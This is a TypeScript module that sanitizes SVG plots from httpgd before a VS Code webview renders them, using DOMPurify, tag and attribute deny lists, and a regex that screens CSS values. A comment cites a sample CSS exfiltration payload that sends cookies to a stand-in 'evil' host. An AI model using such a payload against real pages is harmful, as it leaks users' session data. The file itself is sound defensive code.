import DOMPurifyDefault from 'dompurify';
import type { DOMPurify } from 'dompurify';

/**
 * Resolve a usable DOMPurify instance.
 *
 * In the webview (real browser context), the default export is already
 * initialized against `window` — `.sanitize` is callable directly.
 *
 * In Bun + jsdom tests (no real browser), the default export is the
 * factory: a function that takes a `WindowLike` and returns the
 * initialized instance. We detect that and invoke it with the global
 * `window` the test setup installs.
 *
 * Resolved once and memoized so we don't re-invoke the factory on
 * every call.
 */
let _dompurify: DOMPurify | null = null;
function get_dompurify(): DOMPurify {
    if (_dompurify) return _dompurify;
    const candidate = DOMPurifyDefault as unknown as
        | DOMPurify
        | ((root: unknown) => DOMPurify);
    if (typeof (candidate as DOMPurify).sanitize === 'function') {
        _dompurify = candidate as DOMPurify;
    } else if (typeof candidate === 'function') {
        const win = (globalThis as { window?: unknown }).window ?? globalThis;
        _dompurify = (candidate as (root: unknown) => DOMPurify)(win);
    } else {
        throw new Error('sanitize_svg: could not resolve a DOMPurify instance');
    }
    _dompurify.addHook('uponSanitizeAttribute', (element, attribute) => {
        if (!stays_in_document(element, attribute.attrName, attribute.attrValue)) {
            attribute.keepAttr = false;
        }
    });
    return _dompurify;
}

/** `data:` address of a PNG, up to the end of the signature every PNG starts with. */
const EMBEDDED_PNG_START = 'data:image/png;base64,iVBORw0KGgo';

/** A keyword or a color, or a reference to an element of the same document. */
const PAINT_OR_LOCAL_REFERENCE_RE =
    /^(?:[^(\\]*|(?:rgb|hsl)a?\([^()\\]*\)|url\(["']?#[^()\\]*\))$/i;

/**
 * Whether an attribute makes the browser load nothing. These are all the
 * attributes DOMPurify allows that can hold an address; the names come in
 * lower case.
 *
 *  - The address of an `<image>` has to be an embedded PNG, which is how
 *    httpgd writes every raster image. The check looks for a character that
 *    doesn't belong: matching the whole address, as in `/^[A-Za-z0-9+/]*$/`,
 *    takes memory for each character, and a photo has tens of millions.
 *  - Anything else may refer to an element of the plot, as in
 *    `clip-path="url(#c0)"`. The other values are matched against what is
 *    known to be harmless, because CSS has many ways to write an address
 *    (`image-set()`, or `u\72l()` for `url()`).
 */
function stays_in_document(element: Element, name: string, value: string): boolean {
    switch (name) {
        case 'href':
        case 'xlink:href':
            if (element.nodeName.toLowerCase() !== 'image') return value.startsWith('#');
            return value.startsWith(EMBEDDED_PNG_START)
                && !/[^A-Za-z0-9+/=]/.test(value.slice(EMBEDDED_PNG_START.length));
        case 'fill':
        case 'stroke':
        case 'filter':
        case 'clip-path':
        case 'mask':
        case 'marker-start':
        case 'marker-mid':
        case 'marker-end':
            return PAINT_OR_LOCAL_REFERENCE_RE.test(value);
        default:
            return true;
    }
}

/**
 * Sanitize an SVG document fetched from httpgd before injecting it into
 * the webview via `{@html ...}`. Inline SVG content lives in the same
 * document as the webview's CSS, so a malicious R user emitting
 * `<script>`, event-handler attributes, or CSS-exfiltration vectors
 * could exploit the webview if the content reached the DOM unfiltered.
 *
 * Threat model: the user runs R code; an R session can already exfil
 * data or RCE on the host, so this is defense-in-depth, not a primary
 * security boundary. Still, the cost is low and the value is real.
 *
 * Configuration choices (kept in lockstep with the spec at
 * `docs/superpowers/specs/2026-05-25-plot-viewer-vscode-theme-toggle-design.md`,
 * §Sanitization):
 *
 *  - `USE_PROFILES: { svg: true, svgFilters: true }`: enable the SVG and
 *    SVG-filter element/attribute allowlists. Default profile would
 *    pass HTML elements through, which we don't want.
 *
 *  - `FORBID_TAGS`: deny SVG-profile-permitted elements that carry real
 *    attack surface:
 *      - `<use>` / `<feImage>`: can reference external resources via
 *        href / xlink:href.
 *      - `<a>`: SVG-specific click semantics interfere with the right-
 *        click → Copy contextmenu handler on the plot host div.
 *      - `<style>`: CSS-exfiltration via `@import url(...)` — the
 *        sister channel to inline `style=` attrs. httpgd does send one:
 *        it holds the defaults of the properties it leaves out of the
 *        shapes. `App.svelte` sets the same defaults.
 *      - `<foreignObject>`: hosts arbitrary HTML inside SVG, far wider
 *        attack surface than SVG itself.
 *
 *  - `<image>` is allowed: httpgd draws raster images with it
 *    (`rasterImage()`, `geom_raster()`, the color bar of a legend, maps).
 *    `stays_in_document` removes its address unless it is an embedded
 *    PNG, and an `<image>` without an address draws and loads nothing.
 *    The panel CSP is the second line: `img-src` has `data:` and no web
 *    address, not even httpgd's.
 *
 *  - `FORBID_ATTR: ['style']`: the load-bearing line. The panel CSP
 *    keeps `style-src 'unsafe-inline'` (required for Svelte scoped
 *    styles), so a `<rect style="background:url(//evil/?cookie)">`
 *    could exfiltrate via CSS request. httpgd actually emits its
 *    colors as inline `style="fill: #...; stroke: #..."` declarations
 *    (NOT as `fill=`/`stroke=` attributes), so we run a preprocessing
 *    pass that migrates the safe presentation-property subset out of
 *    `style=` into proper attributes before DOMPurify strips what
 *    remains. See `migrate_inline_styles_to_attributes`.
 *
 *  - We intentionally do NOT add `class` / `xmlns` / `viewBox` to
 *    `ADD_ATTR`. The SVG profile already preserves them by default;
 *    adding them was a misleading "forward-compat" claim in an earlier
 *    spec revision. The real guard against a future DOMPurify profile
 *    change is the regression test in
 *    `tests/bun/plot-webview-sanitize.test.ts` asserting that
 *    `<svg class="httpgd">` survives sanitization with class and
 *    viewBox intact.
 *
 * Pinned to dompurify@3.4.5 — record the version in
 * `editors/vscode/package.json` (NOT the root) so an unintended bump
 * can't silently relax these protections.
 */
/**
 * SVG presentation properties safe to migrate from inline `style=` into
 * the matching attribute. Every entry produces no network requests and
 * no script execution at the property level — the value still gets a
 * per-declaration `UNSAFE_VALUE_RE` screen to drop anything that snuck
 * a `url(...)`, `expression(...)`, `javascript:`, or `@`-rule into a
 * place CSS happens to permit it.
 *
 * Limited to the subset httpgd actually emits today (fill/stroke/
 * font/opacity) plus a handful of close relatives so a future httpgd
 * tweak doesn't silently lose colors. Keep this list narrow — every
 * addition must be a property that is (a) a real SVG presentation
 * attribute and (b) cannot reference an external resource.
 */
const SAFE_STYLE_PROPS: ReadonlySet<string> = new Set([
    'fill', 'fill-opacity', 'fill-rule',
    'stroke', 'stroke-width', 'stroke-linecap', 'stroke-linejoin',
    'stroke-dasharray', 'stroke-dashoffset', 'stroke-miterlimit', 'stroke-opacity',
    'opacity',
    'font-size', 'font-family', 'font-style', 'font-weight', 'font-variant',
    'text-anchor', 'dominant-baseline', 'alignment-baseline',
    'color', 'visibility',
]);

/**
 * Reject any CSS value containing a network-fetching function call,
 * a CSS at-rule, a JavaScript URL, or a CSS expression. Case-insensitive
 * because CSS keywords are.
 */
const UNSAFE_VALUE_RE = /url\s*\(|expression\s*\(|javascript:|@/i;

/**
 * HTML-escape characters that would otherwise break out of a
 * double-quoted attribute value. We do not entity-escape `>` because
 * SVG attribute values may legitimately contain `>` once double-quoted,
 * but we escape `<` defensively in case a declaration value contained
 * an embedded tag-looking fragment (it shouldn't, but better safe).
 */
function escape_attr_value(value: string): string {
    return value
        .replace(/&/g, '&amp;')
        .replace(/"/g, '&quot;')
        .replace(/</g, '&lt;');
}

/**
 * Migrate the `style="prop: val; ..."` declarations httpgd uses into
 * separate SVG presentation attributes for the safe subset. Any
 * declaration whose property isn't in `SAFE_STYLE_PROPS`, or whose
 * value matches `UNSAFE_VALUE_RE`, is dropped silently. The original
 * `style=` attribute is removed entirely; DOMPurify's `FORBID_ATTR`
 * then has nothing left to strip on the safe path.
 *
 * Why preprocessing (not a DOMPurify hook): the regex-based migration
 * runs in linear time over the SVG text without instantiating a DOM
 * twice, and it's testable in isolation. The two-pass approach also
 * keeps the sanitize step ignorant of httpgd specifics — DOMPurify's
 * config is still the security-relevant surface.
 *
 * Quote handling: httpgd emits both `style="..."` and `style='...'`
 * forms; the second form often contains an inner `"Arial"` font-family
 * value. We match each quote style with its own regex so the inner
 * quote can never terminate the match early.
 */
function migrate_inline_styles_to_attributes(svgText: string): string {
    // Two passes because a single character-class regex can't express
    // "this quote OR that quote, but not the other one inside" — splitting
    // by quote lets the inner-quote case (font-family: "Arial" inside
    // `style='...'`) match cleanly.
    return svgText
        .replace(/\sstyle="([^"]*)"/gi, (_m, decls) => style_declarations_to_attributes(decls))
        .replace(/\sstyle='([^']*)'/gi, (_m, decls) => style_declarations_to_attributes(decls));
}

/**
 * The attributes, each with a leading space, that replace one `style=` value.
 * `prepare-svg.ts` uses it too, so that both of its paths agree.
 */
export function style_declarations_to_attributes(declarations: string): string {
    const attrs: string[] = [];
    for (const decl of declarations.split(';')) {
        const colon = decl.indexOf(':');
        if (colon < 0) continue;
        const prop = decl.slice(0, colon).trim().toLowerCase();
        const value = decl.slice(colon + 1).trim();
        if (!prop || !value) continue;
        if (!SAFE_STYLE_PROPS.has(prop)) continue;
        if (UNSAFE_VALUE_RE.test(value)) continue;
        attrs.push(`${prop}="${escape_attr_value(value)}"`);
    }
    return attrs.length === 0 ? '' : ' ' + attrs.join(' ');
}

export function sanitize_svg(text: string): string {
    // Pre-migrate httpgd's inline style declarations into SVG attribute
    // form so the colors and fonts survive DOMPurify's `FORBID_ATTR`
    // pass. Without this, every fill/stroke/font is stripped, the SVG
    // renders in default paint (black on transparent), and on a dark
    // VS Code theme the plot is effectively invisible until the
    // "Apply VS Code theme" overlay forces a foreground color.
    const preprocessed = migrate_inline_styles_to_attributes(text);
    const out = get_dompurify().sanitize(preprocessed, {
        USE_PROFILES: { svg: true, svgFilters: true },
        FORBID_TAGS: ['use', 'a', 'style', 'foreignObject', 'feImage'],
        FORBID_ATTR: ['style'],
    });
    // DOMPurify's `sanitize` can return a TrustedHTML object on
    // platforms with Trusted Types; coerce to string so the caller's
    // `{@html}` consumer always receives a primitive.
    return typeof out === 'string' ? out : String(out);
}
